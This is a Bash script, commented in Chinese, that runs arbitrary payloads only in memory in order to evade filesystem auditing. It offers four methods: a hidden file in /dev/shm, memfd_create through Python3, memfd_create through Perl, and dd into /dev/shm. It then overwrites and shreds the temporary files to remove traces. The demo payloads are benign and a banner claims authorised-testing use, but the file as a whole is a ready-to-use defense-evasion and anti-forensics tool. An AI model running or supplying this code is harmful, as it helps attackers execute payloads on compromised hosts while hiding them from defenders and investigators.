#!/bin/bash
# ============================================================
# 内存执行 (Memory-Only Execution)
# 用途: 在不落盘的情况下执行二进制/脚本，规避文件系统审计
# 警告: 仅用于授权安全测试
# ============================================================

set -euo pipefail

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

log_info()  { echo -e "${GREEN}[+]${NC} $*"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $*"; }
log_error() { echo -e "${RED}[-]${NC} $*"; }
log_step()  { echo -e "[*] $*"; }

# ============================================================
# 检测可用的内存执行方法
# ============================================================
detect_methods() {
    log_step "检测可用的内存执行方法..."
    local methods=()

    if [ -d /dev/shm ] && [ -w /dev/shm ]; then
        methods+=("/dev/shm tmpfs")
        log_info "/dev/shm 可写 (tmpfs)"
    else
        log_warn "/dev/shm 不可用或不可写"
    fi

    if command -v python3 &>/dev/null; then
        if python3 -c "import os; os.memfd_create('test', 0)" 2>/dev/null; then
            methods+=("python3 memfd_create")
            log_info "Python3 memfd_create 可用"
        else
            log_warn "Python3 memfd_create 不可用"
        fi
    fi

    if command -v perl &>/dev/null; then
        if perl -e 'use POSIX; my $fd = POSIX::memfd_create("", 0); exit 0 if defined $fd;' 2>/dev/null; then
            methods+=("perl memfd_create")
            log_info "Perl memfd_create 可用"
        else
            log_warn "Perl memfd_create 不可用"
        fi
    fi

    echo ""
    log_info "可用方法: ${#methods[@]} 个"
    for m in "${methods[@]}"; do
        echo "  - ${m}"
    done
    return 0
}

# ============================================================
# 方法1: /dev/shm tmpfs 执行
# /dev/shm 是基于内存的 tmpfs 文件系统
# 写入的文件仅存在于内存中，不写入磁盘
# ============================================================
method_devshm() {
    log_step "=== 方法1: /dev/shm tmpfs 执行 ==="

    if [ ! -d /dev/shm ] || [ ! -w /dev/shm ]; then
        log_error "/dev/shm 不可用"
        return 1
    fi

    local rand_name
    rand_name=$(head -c 8 /dev/urandom | od -An -tx1 | tr -d ' \n')
    local shm_path="/dev/shm/.mem_${rand_name}"

    log_step "步骤1: 准备要执行的脚本"
    local payload="${1:-#!/bin/sh
echo '[+] /dev/shm 内存执行成功!'
echo '[+] 当前用户: '$(id)
echo '[+] 主机名: '$(hostname)
}"

    log_step "步骤2: 写入 /dev/shm"
    echo "$payload" > "$shm_path"
    chmod +x "$shm_path"
    log_info "载荷已写入: ${shm_path}"

    log_step "步骤3: 执行载荷"
    echo "--- 执行输出 ---"
    /bin/sh "$shm_path" 2>&1 || true
    echo "--- 执行完毕 ---"

    log_step "步骤4: 立即清理痕迹"
    dd if=/dev/urandom of="$shm_path" bs=1 count=$(stat -c%s "$shm_path" 2>/dev/null || echo 100) 2>/dev/null || true
    rm -f "$shm_path"
    log_info "临时文件已安全删除"

    if [ ! -f "$shm_path" ]; then
        log_info "清理验证: 文件已不存在"
    else
        log_warn "文件可能仍然存在!"
    fi

    return 0
}

# ============================================================
# 方法2: Python3 memfd_create
# memfd_create 是 Linux 3.17+ 的系统调用
# 创建一个完全匿名的内存文件，无任何文件系统路径
# ============================================================
method_python_memfd() {
    log_step "=== 方法2: Python3 memfd_create ==="

    if ! command -v python3 &>/dev/null; then
        log_error "Python3 不可用"
        return 1
    fi

    local payload="${1:-import os
print('[+] Python memfd_create 内存执行成功!')
print('[+] PID:', os.getpid())
print('[+] UID:', os.getuid())
}"

    python3 << PYEOF
import os
import sys

payload = """${payload}"""

try:
    # 步骤1: 创建匿名内存文件
    fd = os.memfd_create('mem_exec', 0)
    print(f'[*] memfd 已创建: fd={fd}')
    print(f'[*] /proc/self/fd/{fd} -> {os.readlink(f"/proc/self/fd/{fd}")}')

    # 步骤2: 写入载荷到内存文件
    payload_bytes = payload.encode('utf-8')
    os.write(fd, payload_bytes)
    print(f'[*] 载荷已写入 ({len(payload_bytes)} 字节)')

    # 步骤3: 将文件指针重置到开头
    os.lseek(fd, 0, os.SEEK_SET)

    # 步骤4: 执行 (通过 fd 路径)
    fd_path = f'/proc/self/fd/{fd}'
    print(f'[*] 通过 {fd_path} 执行...')

    print('--- 执行输出 ---')
    pid = os.fork()
    if pid == 0:
        os.execvp('python3', ['python3', fd_path])
    else:
        _, status = os.waitpid(pid, 0)
        print(f'--- 退出码: {os.WEXITSTATUS(status)} ---')

    os.close(fd)
    print('[+] memfd 已关闭')

except AttributeError:
    print('[-] memfd_create 不可用 (内核版本 < 3.17 或 Python < 3.3)')
    print('[*] 回退到 subprocess...')
    import subprocess
    result = subprocess.run(['python3', '-c', payload], capture_output=True, text=True)
    print(result.stdout)
    if result.stderr:
        print(f'[stderr] {result.stderr}', file=sys.stderr)

except Exception as e:
    print(f'[-] memfd 执行失败: {e}')
    sys.exit(1)
PYEOF

    return $?
}

# ============================================================
# 方法3: Perl memfd_create
# 使用 Perl 的 POSIX 模块调用 memfd_create
# ============================================================
method_perl_memfd() {
    log_step "=== 方法3: Perl memfd_create ==="

    if ! command -v perl &>/dev/null; then
        log_error "Perl 不可用"
        return 1
    fi

    local payload="${1:-#!/bin/sh
echo '[+] Perl memfd 内存执行成功!'
id
hostname
}"

    PAYLOAD="$payload" perl << 'PERLEOF'
use POSIX;
use strict;
use warnings;

my $payload = $ENV{PAYLOAD} || '#!/bin/sh
echo "[+] Perl memfd 执行成功"
id
';

my $fd;
eval {
    $fd = POSIX::memfd_create("perl_mem", 0);
};

if (!defined $fd) {
    print "[-] memfd_create 失败: $@\n";
    print "[*] 回退到 /dev/shm...\n";
    my $tmpfile = "/dev/shm/.perl_mem_" . int(rand(100000));
    open(my $fh, '>', $tmpfile) or die "无法创建临时文件: $!";
    print $fh $payload;
    close($fh);
    chmod 0755, $tmpfile;
    system($payload);
    unlink $tmpfile;
    exit 0;
}

print "[*] memfd 已创建: fd=$fd\n";

my $bytes = syswrite(*{$fd}, $payload);
print "[*] 写入 $bytes 字节\n";

my $fd_path = "/proc/self/fd/$fd";
print "[*] FD 路径: $fd_path\n";

print "--- 执行输出 ---\n";

my $pid = fork();
if ($pid == 0) {
    exec("/bin/sh", $fd_path) or die "exec 失败: $!";
} else {
    waitpid($pid, 0);
    print "--- 执行完毕 ---\n";
}

close(*{$fd});
print "[+] memfd 已关闭\n";
PERLEOF

    return $?
}

# ============================================================
# 方法4: dd 写入 /dev/shm + 执行 + 清理 (组合方案)
# 最简单的落地方案，适用于 /tmp 被 noexec 挂载的情况
# ============================================================
method_dd_devshm() {
    log_step "=== 方法4: dd 到 /dev/shm 执行 ==="

    if [ ! -w /dev/shm ]; then
        log_error "/dev/shm 不可写"
        return 1
    fi

    local rand_name
    rand_name=$(head -c 8 /dev/urandom | od -An -tx1 | tr -d ' \n')
    local shm_path="/dev/shm/.dd_${rand_name}"

    local payload="${1:-#!/bin/sh
echo '[+] dd /dev/shm 执行成功!'
echo '[+] 用户: '$(id)
echo '[+] 时间: '$(date)
}"

    log_step "步骤1: 使用 dd 写入载荷"
    echo "$payload" | dd of="$shm_path" bs=1 2>/dev/null
    chmod +x "$shm_path"
    log_info "载荷已写入: ${shm_path}"

    log_step "步骤2: 执行"
    echo "--- 执行输出 ---"
    "$shm_path" 2>&1 || /bin/sh "$shm_path" 2>&1 || true
    echo "--- 执行完毕 ---"

    log_step "步骤3: 安全清理"
    if command -v shred &>/dev/null; then
        shred -uzn 1 "$shm_path" 2>/dev/null || rm -f "$shm_path"
    else
        dd if=/dev/urandom of="$shm_path" bs=1 count=$(stat -c%s "$shm_path" 2>/dev/null || echo 50) 2>/dev/null || true
        rm -f "$shm_path"
    fi
    log_info "清理完成"

    return 0
}

# ============================================================
# 主函数: 自动选择最佳方法并执行
# ============================================================
main() {
    echo "============================================"
    echo "  内存执行 (Memory-Only Execution)"
    echo "  仅用于授权安全测试"
    echo "============================================"
    echo ""

    log_step "环境信息:"
    echo "  用户: $(id)"
    echo "  内核: $(uname -r)"
    echo "  Shell: ${SHELL}"
    echo ""

    detect_methods
    echo ""

    local payload="${1:-}"

    case "${2:-auto}" in
        1|devshm)  method_devshm "$payload" ;;
        2|memfd)   method_python_memfd "$payload" ;;
        3|perl)    method_perl_memfd "$payload" ;;
        4|dd)      method_dd_devshm "$payload" ;;
        auto|all)
            local success=1
            if command -v python3 &>/dev/null; then
                method_python_memfd "$payload" && success=0
            fi
            if [ $success -ne 0 ]; then
                method_devshm "$payload" && success=0
            fi
            if [ $success -ne 0 ] && command -v perl &>/dev/null; then
                method_perl_memfd "$payload" && success=0
            fi
            if [ $success -ne 0 ]; then
                method_dd_devshm "$payload" && success=0
            fi
            ;;
        *)
            echo "用法: $0 [载荷] [方法]"
            echo "  载荷: 要执行的脚本内容 (可选)"
            echo "  方法: 1/devshm, 2/memfd, 3/perl, 4/dd, auto"
            exit 1
            ;;
    esac
}

main "$@"
